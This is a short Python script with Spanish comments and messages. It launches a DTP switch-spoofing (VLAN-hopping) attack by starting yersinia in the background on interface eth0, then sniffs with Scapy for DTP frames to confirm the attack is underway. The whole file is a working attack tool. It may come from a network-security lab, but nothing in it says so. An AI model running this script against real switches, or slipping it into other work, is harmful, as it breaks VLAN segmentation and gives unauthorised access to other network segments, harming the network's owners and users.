from scapy.all import *
import subprocess
import time

print("[*] Iniciando ataque ...")

def ejecutar_ataque():
    print("[+] Lanzando inyeccion DTP mediante yersinia ...")
    
    try:
        # Ejecuta Yersinia en segundo plano para el ataque de Switch Spoofing
        subprocess.Popen(["yersinia", "dtp", "-attack", "1", "-i", "eth0"],
                         stdout=subprocess.DEVNULL,
                         stderr=subprocess.DEVNULL)
        
        print("[*] Ataque en curso. Monitoreando trafico con Scapy ...")
        
        # Sniffing para verificar que las tramas DTP están saliendo/llegando
        sniff(iface="eth0", filter="ether host 01:00:0c:cc:cc:cc", count=5)
        print("[!] Verificacion de Scapy completada. Revisa el switch")
        
    except Exception as e:
        print(f"[-] Error al lanzar el subproceso: {e}")

if __name__ == "__main__":
    ejecutar_ataque()
